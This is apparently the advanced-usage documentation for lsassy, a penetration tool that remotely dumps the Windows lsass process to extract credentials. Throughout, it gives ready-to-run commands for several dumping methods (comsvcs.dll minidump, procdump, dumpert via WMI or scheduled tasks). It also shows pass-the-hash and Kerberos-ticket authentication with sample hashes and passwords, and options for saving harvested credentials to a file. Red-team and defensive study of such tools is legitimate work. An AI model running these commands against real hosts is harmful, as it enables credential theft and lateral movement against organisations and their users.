# Advanced Usage

Different lsass dumping methods are implemented in **lsassy**, and some option are provided to give control to the user on how the tool will proceed.

## Internal working

**lsassy** is divided in modules

```
                   +-----------+
                   |   Writer  |
                   +-----+-----+
                         |
                         |
 +----------+      +-----+-----+    +------------+
 |  Parser  |------|   Core    |----| Connection |
 +----------+      +-----+-----+    +------------+
                         |
                         |
                   +-----------+    +----------+
                   |   Dumper  |----|   File   |
                   +-----+-----+    +----------+
                         |
                         |
                   +-----------+
                   |    Exec   |-+
                   |  Methods  | |-+
                   +-----+-----+ | |
                     +-----------+ |
                      +------------+
```

### Core module

This module is the orchestrator. It creates lsassy class with provided arguments and options, and then calls the different modules to retrieve credentials.

### Logger module

This module is used for logging purpose.

### Connection module

This is a layer built over Impacket to handle connections to remote host and low level file operation

### File module

This is a layer built over Impacket to behave like a python built-in file object. It overrides methods like open, read, seek, or close.

### Dumper module

This module is where all the dumping logic happens. Depending on the method used, it will execute code on remote host to dump lsass using provided method.

### Parser module

This module relies on pypykatz and uses **lsassy** file module to remotely parse lsass dump

### Writer module

This module handles the output part, either to the screen in different formats and/or write results to a file

## Dumping methods

This tool can dump lsass in different ways.

Dumping methods (`-m` or `--method`)
* **0**: Try all methods (dll then procdump then dumpert) to dump lsass, stop on success (Requires --procdump if dll method fails, --dumpert if procdump method fails)
* **1**: comsvcs.dll method, stop on success (default)
* **2**: Procdump method, stop on success (Requires --procdump)
* **3**: comsvcs.dll + Powershell method, stop on success
* **4**: comsvcs.dll + cmd.exe method
* **5**: dumpert method (Requires --dumpert)

### comsvcs.dll method

This method **only uses built-in Windows files** to extract remote credentials. It uses **minidump** function from **comsvcs.dll** to dump **lsass** process.

This method can only be used when context has **SeDebugPrivilege**. This privilege is either in Powershell local admin context, or cmd.exe SYSTEM context.

Two execution methods can be used.
1. **WMIExec** with cmd.exe (no SeDebugPrivilege), or powershell (SeDebugPrivilege)
2. **ScheduledTasks** with SYSTEM context (SeDebugPrivilege)

### Procdump method

This method uploads **procdump.exe** from SysInternals to dump **lsass** process. It will first try to execute
procdump using WMI, and if it fails it will create a remote task, execute it and delete it.

### Dumpert method

This method uploads **dumpert.exe** from [outflanknl](https://github.com/outflanknl/Dumpert) to dump **lsass** process. It will first try to execute procdump using WMI, and if it fails it will create a remote task, execute it and delete it.


#### Examples

```bash
lsassy -d adsec.local -u pixis -p h4cknd0 dc01.adsec.local -m 0 --procdump /opt/Sysinternals/procdump.exe --dumpert /opt/Sysinternals/dumpert.exe
lsassy -d adsec.local -u pixis -p h4cknd0 dc01.adsec.local -m 1
lsassy -d adsec.local -u pixis -p h4cknd0 dc01.adsec.local -m 2 --procdump /opt/Sysinternals/procsdump.exe
lsassy -d adsec.local -u pixis -p h4cknd0 dc01.adsec.local -m 3
lsassy -d adsec.local -u pixis -p h4cknd0 dc01.adsec.local -m 4
lsassy -d adsec.local -u pixis -p h4cknd0 dc01.adsec.local -m 5 --dumpert /opt/Sysinternals/dumpert.exe
```

## Authentication methods

There are three different ways to authenticate against remote targets using **lsassy**. The only requirement is that the user needs to have local administration rights on the remote targets.

### Cleartext credentials

First and most obvious one is by using clear text credentials. It can either be a local or domain user.

```bash
# Local user
lsassy -u pixis -p p4ssw0rd server01.adsec.local

# Domain user
lsassy -d adsec.local -u jsnow -p WinterIsComing server01.adsec.local
```

### Pass-the-hash

It is also possible to authenticate using user's NT hash. You can either provide LM:NT or only NT version.

```bash
lsassy -d adsec.local -u jsnow -H 38046f6aa4f7283f9a6b7e1575452109 server01.adsec.local
aad3b435b51404eeaad3b435b51404ee

# Or

lsassy -d adsec.local -u jsnow -H aad3b435b51404eeaad3b435b51404ee:38046f6aa4f7283f9a6b7e1575452109 server01.adsec.local
```

### Kerberos

You can also authenticate using Kerberos. For this to work, you will need to have a valid ticket saved on disk, and ticket's path needs to be provided in `KRB5CCNAME` environment variable. For testing purpose, this can be achieved using impacket **getTGT.py** tool.

```bash
getTGT.py adsec.local/jsnow:WinterIsComing -dc-ip dc01.adsec.local
```

This command will request a TGT and save it in `jsnow.ccache` file.

In order for **lsassy** to know which ticket to use, you'll need to explicitly set the ticket's path in `KRB5CCNAME` environment variable.

```bash
export KRB5CCNAME="/home/pixis/jsnow.ccache"
```

When it's correctly configured, you should be able to use that ticket for authentication using `-k` parameter. Since you're using this ticket, you don't need to provide other authentication information anymore.

```bash
lsassy -k server01.adsec.local
```

Note that for this to work, you will need a valid DNS configuration, either dynamic with a valid DNS server, or static using `hosts` file. Moreover, you should always use FQDN when generating tickets and using **lsassy**, i.e. use `server01.adsec.local` instead of `server01`.

## Output

### Screen format

**lsassy** can output credentials in different formats using `--format` flag

#### Pretty

Default format, nice and clean credentials are displayed with golden colors. In credz we trust.

```
lsassy [-d domain] -u user -p password --format pretty targets
```

#### Json

Displays result in json format. Can be useful when called from a script
```
lsassy [-d domain] -u user -p password --format json targets
```

#### Grep

Grepable output that can be useful in one-liners

```
lsassy [-d domain] -u user -p password --format grep targets
```

#### None

Doesn't display the result. Useful when using `--outfile`
```
lsassy [-d domain] -u user -p password targets --format none
```

### Save in a file

Saves the result in a grepable format in provided file (`--outfile`)
```
lsassy [-d domain] -u user -p password targets --format none --outfile /tmp/credentials.txt
```

### Raw results

If you want to get all the results found in lsass dump, without filtering, you can use the `--raw` flag
```
lsassy [-d domain] -u user -p password targets --raw
```

## Timeout

It happens that targets are slow systems that take a while to dump lsass. If that happens, you can use the `--timeout` flag that will tell **lsassy** to wait `n` seconds before considering that the dump failed.

```
lsassy [-d domain] -u user -p password --timeout <N (seconds)> targets
```